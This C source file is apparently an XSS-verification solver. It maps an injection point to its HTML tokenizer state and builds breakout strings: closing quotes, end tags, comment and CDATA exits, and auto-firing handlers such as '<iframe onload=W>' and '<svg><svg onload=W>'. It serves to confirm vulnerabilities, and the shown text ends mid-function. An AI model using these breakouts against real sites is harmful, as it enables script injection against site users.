/* THE @S HTML-CONTEXT BREAKOUT, CONSTRUCTED — see solve_html.h for why there is no payload list here.
   Every state named below is WHATWG HTML §13.2.5 (https://html.spec.whatwg.org/multipage/parsing.html); the
   escape for each is that state's own exit transition, not a vector chosen beside it. */
#include "solver/solve_html.h"
#include "solver/solve.h"
#include "solver/solve_js.h"
#include "check.h"
#include <lexbor/html/html.h>
#include <lexbor/dom/dom.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "core/dom/node_interface.h"   /* the ONE place a Document is made — see that header */
#include "core/html/event_handler_attribute.h"
#include "core/html/html_parse.h"      /* …and the ONE place one is parsed, which owns the tokens it produces */
#include "core/svg/svg_load_event.h"   /* which svg elements Chrome treats as outermost */
#include "solver/reclaim.h"

/* THE ELIDE TOKEN MUST BE THE LOCATOR'S LENGTH, because renaming the other occurrences is how each occurrence
   is measured in its own state and the rename must not move a single byte offset. Checked by the compiler
   rather than at runtime: a length that stops matching is an edit, not a state a run can reach. */
typedef char solve_html_tokens_are_the_same_length[
    (sizeof SOLVE_HTML_ELIDE == sizeof SOLVE_HTML_LOCATOR) ? 1 : -1];

/* WHERE THE LOCATOR LANDED, as the REAL parse reports it. The three NAME kinds are separated from the value
   kinds deliberately: a hole in an attribute NAME (§13.2.5.33) or a tag NAME (§13.2.5.8) is a different
   escape problem from a hole in a VALUE, and collapsing them would make the derivation answer the value's
   escape for a context it does not fit.
   THERE IS NO CDATA KIND, AND THAT IS A FACT ABOUT THE HTML PARSER RATHER THAN A GAP IN THIS LIST.
   §13.2.5.69 "CDATA section state" says of every character it consumes "Emit the current input character as
   a character token", so the HTML tokenizer turns a CDATA section into TEXT and tree construction never
   builds a CDATASection node - Lexbor agrees by construction, setting `tkz->token->tag_id = LXB_TAG__TEXT`
   before it enters the state. A kind for it could therefore never be REPORTED: the arm that used to crash
   naming §13.2.5.69 was unreachable for every input, while a real hole in a CDATA section arrived here as
   LOC_TEXT and was handed the data state's escape, which cannot leave a CDATA section. The state is still
   named and still escaped - see HOLE_CDATA and `tag_open_is_live` - it is simply not a NODE KIND, because
   the DOM has nothing to say about it. */
enum { LOC_NONE = 0, LOC_TEXT, LOC_COMMENT, LOC_ATTR_VALUE, LOC_ATTR_NAME, LOC_TAG_NAME };

/* Every field points INTO the parsed document and is valid only while it lives — deliberately, because a copy
   would need a bound on an element name that has none (a custom element's name is arbitrarily long). */
typedef struct {
    int kind;
    const lxb_char_t *tag;  size_t tag_n;    /* the element holding it: a text node's PARENT, an attribute's OWNER */
    const lxb_char_t *attr; size_t attr_n;   /* the attribute's name  — LOC_ATTR_VALUE / LOC_ATTR_NAME only */
    /* WHAT THE LOCATOR IS ACTUALLY SITTING IN: the attribute's value for LOC_ATTR_VALUE, and the character
       data for LOC_TEXT / LOC_COMMENT. One field because it is one question — the bytes the discrimination
       re-parses below read back to see what the spliced character did to them. */
    const lxb_char_t *val;  size_t val_n;
    lxb_dom_element_t *el;                   /* the owning element    — LOC_ATTR_VALUE / LOC_ATTR_NAME */
    /* THE LOCATOR BEGINS THE TAG NAME — LOC_TAG_NAME only. It decides whether the attacker CHOOSES the
       element or merely extends the name the page opened, which is the difference between an escape that
       needs a `<` and one that does not. */
    int owns_tag_name;
    /* THE HOLDER IS A FOREIGN ELEMENT — LOC_TEXT only. §13.2.5.42 "Markup declaration open state" enters the
       CDATA section state only where "there is an adjusted current node and it is not an element in the HTML
       namespace", so foreign content is the ONLY place that state can be reached; it is also the only place
       the HTML-only RCDATA/RAWTEXT element names below stop meaning what they mean. */
    int foreign;
} Locate;

/* THE TOKENIZER STATE the attacker's bytes are in. Named after §13.2.5's own states because the escape is that
   state's exit transition — the names are the derivation, not documentation of it. */
typedef enum {
    HOLE_DATA = 0,        /* §13.2.5.1  data state */
    HOLE_RCDATA,          /* §13.2.5.2  RCDATA state */
    HOLE_RAWTEXT,         /* §13.2.5.3  RAWTEXT state */
    HOLE_SCRIPT_DATA,     /* §13.2.5.4  script data state */
    HOLE_PLAINTEXT,       /* §13.2.5.5  PLAINTEXT state — no exit transition exists */
    HOLE_COMMENT,         /* §13.2.5.45 comment state */
    HOLE_ATTR_DOUBLE,     /* §13.2.5.36 attribute value (double-quoted) state */
    HOLE_ATTR_SINGLE,     /* §13.2.5.37 attribute value (single-quoted) state */
    HOLE_ATTR_UNQUOTED,   /* §13.2.5.38 attribute value (unquoted) state */
    HOLE_ATTR_NAME,       /* §13.2.5.33 attribute name state */
    HOLE_TAG_NAME,        /* §13.2.5.8  tag name state */
    HOLE_CDATA            /* §13.2.5.69 CDATA section state — reachable only in foreign content */
} HoleState;

static int mem_has(const lxb_char_t *h, size_t n, const char *needle) {
    size_t m = strlen(needle), i;
    if (!h || n < m) return 0;
    for (i = 0; i + m <= n; i++) if (!memcmp(h + i, needle, m)) return 1;
    return 0;
}
static int name_is(const lxb_char_t *t, size_t n, const char *lit) {
    return t && strlen(lit) == n && !memcmp(t, lit, n);
}
static int mem_begins(const lxb_char_t *h, size_t n, const char *needle) {
    size_t m = strlen(needle);
    return h && n >= m && !memcmp(h, needle, m);
}

/* Document order without a C frame per level — the tree's depth is the CANDIDATE'S data (a breakout that nests
   a million divs is exactly the input this walk exists to read), so descending by recursion would make the
   derivation's own stack attacker-controlled. Lexbor's nodes carry `parent`, so the walk needs no stack. */
static lxb_dom_node_t *walk_next(lxb_dom_node_t *n, const lxb_dom_node_t *root) {
    if (n->first_child) return n->first_child;
    while (n && n != root) {
        if (n->next) return n->next;
        n = n->parent;
    }
    return NULL;
}

/* FIND THE LOCATOR IN THE PARSED TREE. Reports only what the parse says; it never asserts, because the same
   walk runs over the discrimination re-parses below, where a locator the injected character moved is an
   ANSWER rather than a gap. The base parse's caller is what turns an unnameable context into a crash. */
static int locate(lxb_html_document_t *doc, Locate *out) {
    lxb_dom_node_t *root = lxb_dom_interface_node(&doc->dom_document);
    lxb_dom_node_t *n;

    memset(out, 0, sizeof *out);
    for (n = root->first_child; n; n = walk_next(n, root)) {
        if (n->type == LXB_DOM_NODE_TYPE_ELEMENT) {
            lxb_dom_element_t *el = lxb_dom_interface_element(n);
            lxb_dom_attr_t *a;
            size_t tl = 0;
            const lxb_char_t *tn = lxb_dom_element_qualified_name(el, &tl);

            if (mem_has(tn, tl, SOLVE_HTML_LOCATOR)) {
                out->kind = LOC_TAG_NAME; out->tag = tn; out->tag_n = tl;
                out->owns_tag_name = mem_begins(tn, tl, SOLVE_HTML_LOCATOR);
                return 1;
            }
            for (a = lxb_dom_element_first_attribute(el); a; a = lxb_dom_element_next_attribute(a)) {
                size_t al = 0, vl = 0;
                const lxb_char_t *an = lxb_dom_attr_qualified_name(a, &al);
                const lxb_char_t *av = lxb_dom_attr_value(a, &vl);

                if (mem_has(an, al, SOLVE_HTML_LOCATOR)) {
                    out->kind = LOC_ATTR_NAME; out->el = el;
                    out->tag = tn; out->tag_n = tl; out->attr = an; out->attr_n = al;
                    return 1;
                }
                if (mem_has(av, vl, SOLVE_HTML_LOCATOR)) {
                    out->kind = LOC_ATTR_VALUE; out->el = el;
                    out->tag = tn; out->tag_n = tl; out->attr = an; out->attr_n = al;
                    out->val = av; out->val_n = vl;
                    return 1;
                }
            }
            continue;
        }
        if (n->type == LXB_DOM_NODE_TYPE_TEXT || n->type == LXB_DOM_NODE_TYPE_COMMENT) {
            const lxb_dom_character_data_t *cd = (const lxb_dom_character_data_t *)n;

            if (!mem_has(cd->data.data, cd->data.length, SOLVE_HTML_LOCATOR)) continue;
            out->val = cd->data.data; out->val_n = cd->data.length;
            if (n->type == LXB_DOM_NODE_TYPE_COMMENT) out->kind = LOC_COMMENT;
            else {
                out->kind = LOC_TEXT;
                if (n->parent && n->parent->type == LXB_DOM_NODE_TYPE_ELEMENT) {
                    out->tag = lxb_dom_element_qualified_name(lxb_dom_interface_element(n->parent), &out->tag_n);
                    out->foreign = n->parent->ns != LXB_NS_HTML;
                }
            }
            return 1;
        }
    }
    return 0;
}

/* WHICH STATE AN ELEMENT'S TEXT CONTENT IS TOKENIZED IN — the call sites of §13.2.6's own generic RCDATA and
   generic raw text element parsing algorithms, read off the spec rather than remembered: "in head" gives
   `title` to the RCDATA algorithm and `noframes`/`style` to the raw text one, "in body" gives `textarea` the
   RCDATA state directly and `xmp`/`iframe`/`noembed` the raw text algorithm, and `script` runs its own steps
   into §13.2.5.4. `noscript` is RAWTEXT only when scripting is enabled, which in this engine it always is —
   the engine's whole purpose is running the page's scripts. */
static HoleState text_state_of(const lxb_char_t *tag, size_t n) {
    if (name_is(tag, n, "title") || name_is(tag, n, "textarea")) return HOLE_RCDATA;
    if (name_is(tag, n, "style") || name_is(tag, n, "xmp") || name_is(tag, n, "iframe") ||
        name_is(tag, n, "noembed") || name_is(tag, n, "noframes") || name_is(tag, n, "noscript"))
        return HOLE_RAWTEXT;
    if (name_is(tag, n, "script")) return HOLE_SCRIPT_DATA;
    if (name_is(tag, n, "plaintext")) return HOLE_PLAINTEXT;
    return HOLE_DATA;
}

/* WHICH ELEMENTS AUTO-FIRE AN EVENT HANDLER WITH NO USER INTERACTION — a BROWSER FACT, the same kind of fact
   as the RAWTEXT list above, and the reason a constructed escape ends in an executable position instead of a
   guessed payload. §@S: only FIRING proves a PoC, and `onmouseover` needs a click, so a handler that needs one
   is not on this list at any cost.
   `resource` is the attribute whose value must FAIL for the event to be dispatched, or NULL where the element
   fires on insertion alone. It is load-bearing twice: it says which element the DATA-state escape injects (the
   minimal one is the one needing no resource), and it says whether a `<`-free injection onto an element that is
   ALREADY there can fire at all — adding `onerror` to an <img> whose src still loads fires nothing, so the
   vector exists only when the hole sits in that very attribute and the payload's own bytes break it.
   `fails` is the value an escape gives that resource so it fails: empty for `img`, whose HTML §4.8.4.3.5
   "Updating the image data" null-source arm fires `error` with no fetch, so the escape writes the attribute
   bare; `x`, a relative URL whose fetch must fail, for the others.
   Each row's event fired after an innerHTML insertion made after the window's `load`, measured in Chrome for
   Testing 155.0.8059.84 (img with an empty or a failing src; `input` as type=image and `link` as a stylesheet).
   `<embed src=x onerror>` fired in no insertion mode there, so it is not a row. Nor is `svg`, whose `load`
   is not an insertion's: Chrome sends a nested svg its `load` when a fragment parse pops it, connected or not
   (core/svg/svg_load_event.c), which autofire_svg_nested and firing_element read from the parse context. */
static const struct { const char *tag; const char *event; const char *resource; const char *fails; } AUTOFIRE[] = {
    { "iframe", "onload",  NULL,   NULL },   /* HTML §4.8.5: a srcless iframe loads about:blank and fires `load` */
    { "img",    "onerror", "src",  ""   },
    { "input",  "onerror", "src",  "x"  },
    { "source", "onerror", "src",  "x"  },
    { "audio",  "onerror", "src",  "x"  },
    { "video",  "onerror", "src",  "x"  },
    { "link",   "onerror", "href", "x"  },
    { "object", "onerror", "data", "x"  },
};
#define AUTOFIRE_N ((int)(sizeof AUTOFIRE / sizeof AUTOFIRE[0]))

/* HOW MANY OF THOSE ROWS FIRE ON INSERTION ALONE. They are the ones listed FIRST, so the minimal firing
   element is row 0 and the answer is an INDEX rather than a search. The count and the ordering are two
   hand-written statements of one fact, so they are reconciled where they are read (`firing_element`) — a
   check whose two sides can actually disagree, which is what stood here and was not: a loop over a build
   constant, looking for a row that build constant contains, returned at row 0 for every input, so the abort
   behind it could not fire for ANY state of the program and asserted nothing about any run. */
#define AUTOFIRE_INSERTION_N 1
typedef char solve_html_autofire_has_an_insertion_row[
    (AUTOFIRE_INSERTION_N >= 1 && AUTOFIRE_INSERTION_N < AUTOFIRE_N) ? 1 : -1];

static int autofire_of(const lxb_char_t *tag, size_t n) {
    int i;
    for (i = 0; i < AUTOFIRE_N; i++) if (name_is(tag, n, AUTOFIRE[i].tag)) return i;
    return -1;
}

/* Whether the hole's element is an `svg` the parse nests, whose `onload` Chrome dispatches when the fragment
   parser pops it, with no resource and no insertion. */
static int autofire_svg_nested(const Locate *lo) {
    return lo->el != NULL && !svg_load_is_outermost_svg(lxb_dom_interface_node(lo->el)) &&
           lxb_dom_interface_node(lo->el)->ns == LXB_NS_SVG && lxb_dom_interface_node(lo->el)->local_name == LXB_TAG_SVG;
}

/* DOES THIS ELEMENT ALREADY CARRY THE ATTRIBUTE — asked of the element the PROBE parse put the hole in, which
   is the same element the breakout run builds, because the template around the hole is the page's and does not
   change between two candidate runs. It decides whether the resource an `onerror` needs can be SUPPLIED: HTML
   §13.2.5.33 "Attribute name state" says that when a token already has an attribute of the same name "this is a
   duplicate-attribute parse error and the new attribute must be removed from the token", so a second `src`
   is discarded and the page's own one still loads. Where there is none, the escape brings its own.
   CARRYING IT IS `lxb_dom_element_has_attribute` — the duplicate-attribute rule above turns on the TOKEN
   having an attribute of that name and says nothing about its value, so `<img src>` carries one. A candidate
   that brings its own `src` to a token that already has one is discarded by §13.2.5.33, and its fire is lost. */
static int has_attribute(lxb_dom_element_t *el, const char *name) {
    return el && lxb_dom_element_has_attribute(el, (const lxb_char_t *)name, strlen(name));
}

/* Row `af`'s resource attribute spelled with its failing value into `b`, its value quoted with `vq`: the bare name
   where that value is empty, which needs no quote whichever separator follows it. */
static void failing_resource(char *b, size_t n, int af, const char *vq) {
    int k;

    DCHECK(af >= 0 && af < AUTOFIRE_N && AUTOFIRE[af].resource && AUTOFIRE[af].fails,
           "a failing resource was spelled for an auto-fire row that names none");
    k = *AUTOFIRE[af].fails ? snprintf(b, n, "%s=%s%s%s", AUTOFIRE[af].resource, vq, AUTOFIRE[af].fails, vq)
                            : snprintf(b, n, "%s", AUTOFIRE[af].resource);
    CHECK(k > 0 && (size_t)k < n, "solve_html: a failing resource did not fit its buffer");
}

/* THE MINIMAL AUTO-FIRING ELEMENT, chosen by a RULE rather than written down: the first row of the table above
   that fires with no resource to break. An <img> is not minimal — it needs a src attribute — and that is the
   whole of why it is not what a data-state escape injects.
   ITS SEPARATOR IS CHOSEN THE SAME WAY THE ATTRIBUTE ESCAPES CHOOSE THEIRS, off the same §13.2.5 transition
   pair: §13.2.5.8 "Tag name state" leaves on whitespace to §13.2.5.32 "Before attribute name state" AND on
   U+002F SOLIDUS to §13.2.5.40 "Self-closing start tag state", whose "Anything else" is a parse error that
   RECONSUMES in the before attribute name state — so `<iframe/onload=W>` (W the witness, solve.h) is the
   spelling for a source that cannot carry a space. Into `b[1]` it writes the element that fires where the
   fragment is never connected, `<svg><svg onload=W>`, whose inner svg gets `load` at its pop. Answers how many
   it wrote, 0 when no spelling survives this source, which is a search that has not solved and not a
   capability that is missing. */
static int firing_element(char b[][160], const SolveDelivered *d) {
    const char *sep = solve_delivered_byte(d, ' ') ? " " : solve_delivered_byte(d, '/') ? "/" : NULL;
    int k;

    DCHECK(AUTOFIRE[AUTOFIRE_INSERTION_N - 1].resource == NULL &&
           AUTOFIRE[AUTOFIRE_INSERTION_N].resource != NULL,
           "the auto-fire table's insertion-firing rows are no longer its first AUTOFIRE_INSERTION_N - the "
           "count and the ordering are two statements of one fact and every construction here reads row 0 as "
           "THE minimal firing element, so a row inserted without moving the count makes each constructed "
           "breakout name an element whose handler waits on a resource nothing has broken");
    if (!sep || !solve_delivered_byte(d, '<') || !solve_delivered_byte(d, '>')) { b[0][0] = 0; return 0; }
    k = snprintf(b[0], sizeof b[0], "<%s%s%s=%s>", AUTOFIRE[0].tag, sep, AUTOFIRE[0].event, solve_witness());
    CHECK(k > 0 && (size_t)k < sizeof b[0], "solve_html: the firing element did not fit its buffer");
    /* The element that fires where the fragment is never connected: a nested svg's parse-end `load`. */
    k = snprintf(b[1], sizeof b[1], "<svg><svg%sonload=%s>", sep, solve_witness());
    CHECK(k > 0 && (size_t)k < sizeof b[1], "solve_html: the parse-end firing element did not fit its buffer");
    return 2;
}

/* AN ESCAPE THE SOURCE CANNOT CARRY IS NOT EMITTED, and this is the one place that decides it — every
   construction below goes through here, so a spelling chosen for one byte cannot smuggle another past the
   constraint. Declining is not a swallowed condition: the candidate would re-run the whole document to arrive
   percent-encoded at its own sink, which is a search state solve.h already reports (`survivedBy` against
   `sourceEncodes`) and never a fire. Answers whether it emitted, so `n` counts escapes that exist. */
static int emit_one(SolveHtmlEmit emit, void *user, int *n, const SolveDelivered *d, const char *fmt, ...) {
    char *b = NULL;
    va_list ap;
    int k, sent;

    va_start(ap, fmt);
    k = vsnprintf(NULL, 0, fmt, ap);
    va_end(ap);
    CHECK(k > 0 && (b = reclaim_malloc((size_t)k + 1)) != NULL, "solve_html: OOM writing a breakout");
    va_start(ap, fmt);
    vsnprintf(b, (size_t)k + 1, fmt, ap);
    va_end(ap);
    sent = solve_delivered_ok(d, b);
    if (sent) { emit(user, b); (*n)++; }
    free(b);
    return sent;
}

/* THE ONE FACT THE DOM DOES NOT RECORD — which of §13.2.5.36/.37/.38 an attribute value is in — asked of the
   REAL PARSER instead of scanned for by hand. A hand scan backwards from the hole for a quote is defeated by
   the first `<div title="a > b" id={}>` it meets; the tokenizer is not, and it is already here.
   The question put to it is the state's own EXIT transition: splice the character that would end THIS state in
   right behind the locator and re-parse. The quote that OPENED the value truncates it there (§13.2.5.36/.37);
   the other quote is an ordinary character in the other quoted state and a parse-error-but-kept character in
   the unquoted one (§13.2.5.38), so it is still in the value afterwards. */
static char *splice(const char *s, size_t at, const char *ins, size_t *plen) {
    size_t n = strlen(s), m = strlen(ins);
    char *out = reclaim_malloc(n + m + 1);

    CHECK(out != NULL, "solve_html: OOM splicing an attribute-state discrimination probe");
    memcpy(out, s, at);
    memcpy(out + at, ins, m);
    memcpy(out + at + m, s + at, n - at + 1);
    *plen = n + m;
    return out;
}

static int quote_ends_value(const char *witness, size_t at, char q) {
    char ins[2];
    size_t wl = 0;
    char *w;
    lxb_html_document_t *doc;
    int ends = 0;

    ins[0] = q; ins[1] = 0;
    w = splice(witness, at, ins, &wl);
    doc = dom_document_create();
    CHECK(doc != NULL, "solve_html: OOM creating an attribute-state discrimination parse");
    if (html_parse_document(doc, DOM_PARSE_ROOT_PRIVATE, HTML_SCRIPTING_DISABLED, (const lxb_char_t *)w, wl) == LXB_STATUS_OK) {
        Locate lo;
        if (locate(doc, &lo) && lo.kind == LOC_ATTR_VALUE)
            ends = memchr(lo.val, q, lo.val_n) == NULL;
    }
    dom_document_destroy(doc);
    free(w);
    return ends;
}

/* Does a name spliced in behind `cont` become a real attribute of the hole's element? It answers the third
   state's exit, which is not a quote: §13.2.5.38 leaves an UNQUOTED value on whitespace for the before attribute
   name state, while in either quoted state the space and the name are simply more value (`cont` " "). And it
   answers whether a continuation another context requires after a quote is a separator here, with `close`
   giving the filler the page's closing quote as its value. */
static int continuation_starts_attribute(const char *witness, size_t at, const char *cont, const char *close) {
    size_t wl = 0;
    char ins[96];
    char *w;
    int k = snprintf(ins, sizeof ins, "%s%s%s", cont, SOLVE_HTML_PAD, close);

    CHECK(k > 0 && (size_t)k < sizeof ins, "solve_html: a continuation probe did not fit its buffer");
    w = splice(witness, at, ins, &wl);
    lxb_html_document_t *doc = dom_document_create();
    int found = 0;

    CHECK(doc != NULL, "solve_html: OOM creating an attribute-state discrimination parse");
    if (html_parse_document(doc, DOM_PARSE_ROOT_PRIVATE, HTML_SCRIPTING_DISABLED, (const lxb_char_t *)w, wl) == LXB_STATUS_OK) {
        Locate lo;
        if (locate(doc, &lo) && lo.kind == LOC_ATTR_VALUE && lo.el) {
            lxb_dom_attr_t *a;
            for (a = lxb_dom_element_first_attribute(lo.el); a; a = lxb_dom_element_next_attribute(a)) {
                size_t al = 0;
                const lxb_char_t *an = lxb_dom_attr_qualified_name(a, &al);
                if (name_is(an, al, SOLVE_HTML_PAD)) { found = 1; break; }
            }
        }
    }
    dom_document_destroy(doc);
    free(w);
    return found;
}

/* …AND THE ONE STATE NO NODE RECORDS AT ALL: §13.2.5.69 "CDATA section state". Its "Anything else" is "Emit
   the current input character as a character token", so a CDATA section's bytes reach the tree as ordinary
   TEXT and are indistinguishable there from data-state text — the DOM has no answer to give, exactly as it
   has none for which of §13.2.5.36/.37/.38 an attribute value is in, and the same real parser is asked.
   THE QUESTION IS THE ONE BYTE THE TWO STATES DISAGREE ABOUT. In the data state a `<` is §13.2.5.6 "Tag open
   state" and a start tag spliced in behind the locator becomes an ELEMENT; inside a CDATA section it is an
   ordinary character and no element appears. Nothing else in the splice can move the parse either way: the
   filler name is ASCII alphanumeric, so it opens no state on either side of the question.
   IT IS ASKED ONLY IN FOREIGN CONTENT, because §13.2.5.42 "Markup declaration open state" reaches the CDATA
   section state only where "there is an adjusted current node and it is not an element in the HTML
   namespace" — so in HTML content the answer is known without a parse, and `<![CDATA[` there is a
   cdata-in-html-content parse error that becomes a §13.2.5.41 bogus comment instead. */
static int tag_open_is_live(const char *witness, size_t at) {
    size_t wl = 0;
    char *w = splice(witness, at, "<" SOLVE_HTML_PAD ">", &wl);
    lxb_html_document_t *doc = dom_document_create();
    int live = 0;

    CHECK(doc != NULL, "solve_html: OOM creating a CDATA-section discrimination parse");
    if (html_parse_document(doc, DOM_PARSE_ROOT_PRIVATE, HTML_SCRIPTING_DISABLED, (const lxb_char_t *)w, wl) == LXB_STATUS_OK) {
        Locate lo;
        /* THE ANSWER IS READ OFF THE LOCATOR'S OWN NODE, never off the document. A `<` the tokenizer
           consumed as §13.2.5.6 "Tag open state" is GONE from the text it was standing in; one it consumed
           as a character token is still sitting there beside the locator. Walking the tree for the filler
           ELEMENT instead would answer the same question by a route a page can confuse — it would report
           the data state for a document that already ships an element of that name, and report it for a
           CDATA hole, which is the direction that emits an escape the section cannot be left by. */
        if (locate(doc, &lo) && lo.kind == LOC_TEXT)
            live = !mem_has(lo.val, lo.val_n, SOLVE_HTML_PAD);
    }
    dom_document_destroy(doc);
    free(w);
    return live;
}

static HoleState attr_state_of(const char *witness, size_t at) {
    int dq = quote_ends_value(witness, at, '"');
    int sq = quote_ends_value(witness, at, '\'');
    int uq = continuation_starts_attribute(witness, at, " ", "");

    DCHECK(dq + sq + uq == 1,
           "the real parser did not agree with itself about which attribute-value state holds the attacker "
           "bytes - HTML 13.2.5.36/.37/.38 are the only three and they are mutually exclusive, so exactly one "
           "of the three exit-transition re-parses must end the value");
    if (dq) return HOLE_ATTR_DOUBLE;
    if (sq) return HOLE_ATTR_SINGLE;
    return HOLE_ATTR_UNQUOTED;
}

/* THE ESCAPE IS THE STATE'S OWN EXIT TRANSITION. Nothing here is chosen; each line is the byte sequence
   §13.2.5 defines as leaving that state, followed by the firing element the table above derives.
   WHERE A STATE HAS TWO EXIT SPELLINGS, THE SOURCE PICKS — see `d` in solve_html.h. That is not a preference
   between equals: §13.2.5.39 "After attribute value (quoted) state" leaves on whitespace and on U+002F SOLIDUS,
   every percent-encode set in URL §1.3 "Percent-encoded bytes" holds SPACE and none of them holds the solidus,
   so for a fragment- or query-carried payload the two spellings are the difference between an escape and no
   escape at all. */
/* THE TWO NAME STATES' ESCAPES — §13.2.5.33 "Attribute name state" and §13.2.5.8 "Tag name state". ONE
   function because their exit transitions are the same two doors, read off the same table:
     - U+003E GREATER-THAN SIGN. §13.2.5.8 switches to the data state and emits the tag outright; §13.2.5.33
       RECONSUMES in §13.2.5.34 "After attribute name state" (not §13.2.5.32 — the two states leave to
       different places and only §13.2.5.8's whitespace exit reaches the before-attribute-name one), whose
       `>` does the same. So `>` ends the tag from either, and behind it is the ordinary data-state escape:
       the firing element.
     - WHITESPACE or U+002F SOLIDUS, and THIS is the escape that needs no `<` at all. §13.2.5.8 goes to
       §13.2.5.32 "Before attribute name state" on whitespace and to §13.2.5.40 "Self-closing start tag
       state" on the solidus, whose "Anything else" is an unexpected-solidus-in-tag parse error that
       RECONSUMES in §13.2.5.32; §13.2.5.33 reconsumes in §13.2.5.34 for both, and its "Anything else" starts
       a new attribute. Either way what follows is an ATTRIBUTE NAME, so a handler can be written there.
   WHAT THE TWO STATES DO NOT SHARE IS WHOSE ELEMENT IT IS. A hole in an attribute name extends an element
   the PAGE chose, so a handler written on it fires only where that element auto-fires. A hole that BEGINS a
   tag name IS the element, so the escape names the minimal firing element itself and needs no `<`, no `>`
   and no auto-firing page element — the strongest breakout this file constructs, and the one a source that
   percent-encodes both angle brackets still carries. Where the locator only EXTENDS a name the page opened
   (`<div{hole}>`) the element stays the page's unknown one, so that door is the `>` above and nothing else.
   THE SOLIDUS SPELLING QUOTES ITS VALUES AND THE WHITESPACE ONE DOES NOT, which is measured against the real
   parser rather than assumed: §13.2.5.38 "Attribute value (unquoted) state" appends the solidus as "anything
   else", so `/src=x/onerror=W/x9pad` puts every byte after the FIRST solidus inside one unquoted `src` —
   only §13.2.5.39 "After attribute value (quoted) state" gives the solidus back its separator meaning.
   AND EVERY SPELLING ENDS ON A BARE FILLER NAME, because the page's own bytes follow the hole and the one
   that breaks the escape is `=`: a template `<img data-{hole}="v">` leaves `="v"` immediately behind the
   injected handler, §13.2.5.38 appends the `=` and both quotes to the value, and the handler becomes
   `W="v"` — an invalid assignment target, which throws before it calls anything. A trailing `x9pad` takes
   that `="v"` as its own value and the handler stays exactly `W`.
   THERE IS NO "THE HOLE IS THE RESOURCE" ARM here, unlike the value escape below, and that is a property of
   the state rather than an omission: the name this state is building CONTAINS the locator, so it is never
   equal to `src`/`href`/`data` and the page's own resource is never the attribute the payload sits in. */
static int construct_name(HoleState st, const Locate *lo, const SolveDelivered *d,
                          char fire[][160], int have_fire, SolveHtmlEmit emit, void *user) {
    const char *sep, *vq, *ev, *res;
    char tail[64];
    int n = 0, af, k;

    for (int f = 0; f < have_fire; f++) emit_one(emit, user, &n, d, ">%s", fire[f]);
    sep = solve_delivered_byte(d, ' ') ? " " : solve_delivered_byte(d, '/') ? "/" : NULL;
    if (!sep) return n;
    vq = *sep != '/' ? "" :
         solve_delivered_byte(d, '"') ? "\"" : solve_delivered_byte(d, '\'') ? "'" : NULL;
    if (!vq) return n;
    k = snprintf(tail, sizeof tail, "%s%s", sep, SOLVE_HTML_PAD);
    CHECK(k > 0 && (size_t)k < sizeof tail, "solve_html: the escape's filler attribute did not fit");
    if (st == HOLE_TAG_NAME) {
        if (!lo->owns_tag_name) return n;
        emit_one(emit, user, &n, d, "%s%s%s=%s%s%s%s",
                 AUTOFIRE[0].tag, sep, AUTOFIRE[0].event, vq, solve_witness(), vq, tail);
        return n;
    }
    af = autofire_of(lo->tag, lo->tag_n);
    if (af < 0 && !autofire_svg_nested(lo)) return n;
    ev = af < 0 ? "onload" : AUTOFIRE[af].event;
    res = af < 0 ? NULL : AUTOFIRE[af].resource;
    if (!res) {
        /* Fires on insertion, or at the nested svg's pop, alone — the handler is the whole escape. */
        emit_one(emit, user, &n, d, "%s%s=%s%s%s%s", sep, ev, vq, solve_witness(), vq, tail);
    } else if (!has_attribute(lo->el, res)) {
        /* THE ELEMENT NEEDS A RESOURCE AND HAS NONE, so the escape supplies one that fails. Where it already
           carries one, §13.2.5.33's own duplicate-attribute rule removes ours from the token and the page's
           still loads, so there is nothing to emit and the search is honestly short one spelling. */
        char rs[32];

        failing_resource(rs, sizeof rs, af, vq);
        emit_one(emit, user, &n, d, "%s%s%s%s=%s%s%s%s", sep, rs, sep, ev, vq, solve_witness(), vq, tail);
    }
    return n;
}

static int construct(HoleState st, const Locate *lo, const SolveDelivered *d, const SolveJoint *j,
                     const char *witness, size_t at, SolveHtmlEmit emit, void *user) {
    char fire[2][160], tail[64];
    const char *q, *sep, *vq, *ev, *res, *need, *seps[2];
    int n = 0, af, have_fire;

    have_fire = firing_element(fire, d);
    switch (st) {
    case HOLE_DATA:
        /* §13.2.5.1: a `<` here is already the tag open state, so the escape IS the firing element. */
        for (int f = 0; f < have_fire; f++) emit_one(emit, user, &n, d, "%s", fire[f]);
        return n;
    case HOLE_RCDATA:
    case HOLE_RAWTEXT:
    case HOLE_SCRIPT_DATA:
        /* §13.2.5.2/.3/.4 leave only through their less-than-sign states, and §13.2.5.11/.14/.17 emit an end
           tag only for the APPROPRIATE one — the element whose start tag opened the state. So the escape is
           that element's end tag and nothing shorter. */
        for (int f = 0; f < have_fire; f++)
            emit_one(emit, user, &n, d, "</%.*s>%s", (int)lo->tag_n, (const char *)lo->tag, fire[f]);
        return n;
    case HOLE_PLAINTEXT:
        /* §13.2.5.5 consumes every remaining character of the input and has no transition out at all. There is
           no escape to construct — not one this file has not built yet, one that does not exist — so the
           search is honestly parked with nothing tried. */
        return 0;
    case HOLE_COMMENT:
        /* §13.2.5.45 -> .50 comment end dash -> .51 comment end, which emits on `>`. */
        for (int f = 0; f < have_fire; f++) emit_one(emit, user, &n, d, "-->%s", fire[f]);
        return n;
    case HOLE_CDATA:
        /* §13.2.5.69 leaves on `]` to §13.2.5.70 "CDATA section bracket state", which leaves on a second `]`
           to §13.2.5.71 "CDATA section end state", whose `>` switches to the data state. `]]>` is the whole
           exit and nothing shorter is one — a `<` inside the section is a character token like any other. */
        for (int f = 0; f < have_fire; f++) emit_one(emit, user, &n, d, "]]>%s", fire[f]);
        return n;
    case HOLE_ATTR_NAME:
    case HOLE_TAG_NAME:
        return construct_name(st, lo, d, fire, have_fire, emit, user);
    case HOLE_ATTR_DOUBLE:
    case HOLE_ATTR_SINGLE:
    case HOLE_ATTR_UNQUOTED:
        break;
    }
    q = st == HOLE_ATTR_DOUBLE ? "\"" : st == HOLE_ATTR_SINGLE ? "'" : "";
    /* TAG INJECTION: end the value with the quote that opened it (nothing, when it was unquoted — §13.2.5.38
       gives `>` its own transition straight to the data state), close the tag, inject the firing element. */
    for (int f = 0; f < have_fire; f++) emit_one(emit, user, &n, d, "%s>%s", q, fire[f]);
    /* …AND THE SAME STATE WITHOUT A `<`, which is a SECOND escape rather than a second guess: §@S(2) is about
       which bytes SURVIVE to the sink, and a source (or a filter) that eats `<` kills the vector above while
       leaving this one — a handler added to the element the hole is already inside. It exists only where that
       element dispatches something on its own, which is what the table above answers. */
